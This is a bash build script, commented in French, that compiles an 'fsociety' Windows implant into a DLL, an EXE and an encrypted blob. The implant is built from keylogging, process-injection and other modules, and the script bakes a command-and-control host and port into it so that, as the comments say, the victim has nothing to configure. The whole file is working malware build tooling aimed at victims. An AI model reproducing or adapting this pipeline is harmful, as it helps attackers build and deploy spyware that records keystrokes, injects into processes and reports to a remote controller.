#!/usr/bin/env bash
# ============================================================================
# Construit le payload Windows (fsociety.dll + fsociety.exe + fsociety.enc)
# en EMBARQUANT l'adresse C2 lue depuis .env.
#
# Le fichier .env reste sur la machine de build : la victime n'a rien à
# configurer. L'adresse est passée au compilateur via -DFS_C2_HOST/-DFS_C2_PORT.
#
# Usage :
#   cp .env.example .env   # une fois, puis éditer C2_HOST
#   ./scripts/build_payload.sh
# ============================================================================
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$ROOT"

if [[ ! -f .env ]]; then
    echo "[!] .env absent : copie .env.example vers .env et renseigne C2_HOST/C2_PORT." >&2
    exit 1
fi

set -a
# shellcheck disable=SC1091
source ./.env
set +a

: "${C2_HOST:?C2_HOST manquant dans .env}"
C2_PORT="${C2_PORT:-4444}"

# Tolère un .env édité sous Windows (fins de ligne CRLF).
C2_HOST="${C2_HOST%$'\r'}"
C2_PORT="${C2_PORT%$'\r'}"

if [[ ! "$C2_PORT" =~ ^[0-9]+$ ]] || (( C2_PORT < 1 || C2_PORT > 65535 )); then
    echo "[!] C2_PORT invalide dans .env : $C2_PORT" >&2
    exit 1
fi

CC="${CC:-x86_64-w64-mingw32-gcc}"

SRC=(
    implant/src/main.c
    implant/src/modules/keylog/keylog.c
    implant/src/modules/fivenine/fivenine.c
    implant/src/modules/config/config.c
    implant/src/modules/injection/injection.c
    implant/src/modules/whiterose/whiterose.c
)
INC=(
    -Iimplant/include
    -Iimplant/src
    -Iimplant/src/modules/fivenine
    -Iimplant/src/modules/keylog
    -Iimplant/src/modules/config
    -Iimplant/src/modules/injection
    -Iimplant/src/modules/whiterose
)
LIBS=(-lws2_32 -ladvapi32 -luser32 -lshell32 -lntdll)

CFG=(-DFS_C2_HOST="\"${C2_HOST}\"" -DFS_C2_PORT="${C2_PORT}")

echo "[*] C2 embarqué : ${C2_HOST}:${C2_PORT}"

"$CC" -m64 -shared -DBUILD_DLL "${CFG[@]}" -o fsociety.dll \
    "${SRC[@]}" "${INC[@]}" "${LIBS[@]}"
echo "[+] fsociety.dll"

"$CC" -m64 -mwindows "${CFG[@]}" -o fsociety.exe \
    "${SRC[@]}" "${INC[@]}" "${LIBS[@]}"
echo "[+] fsociety.exe"

python3 encrypt.py
echo "[+] fsociety.enc"
sha256sum fsociety.exe fsociety.enc fsociety.dll
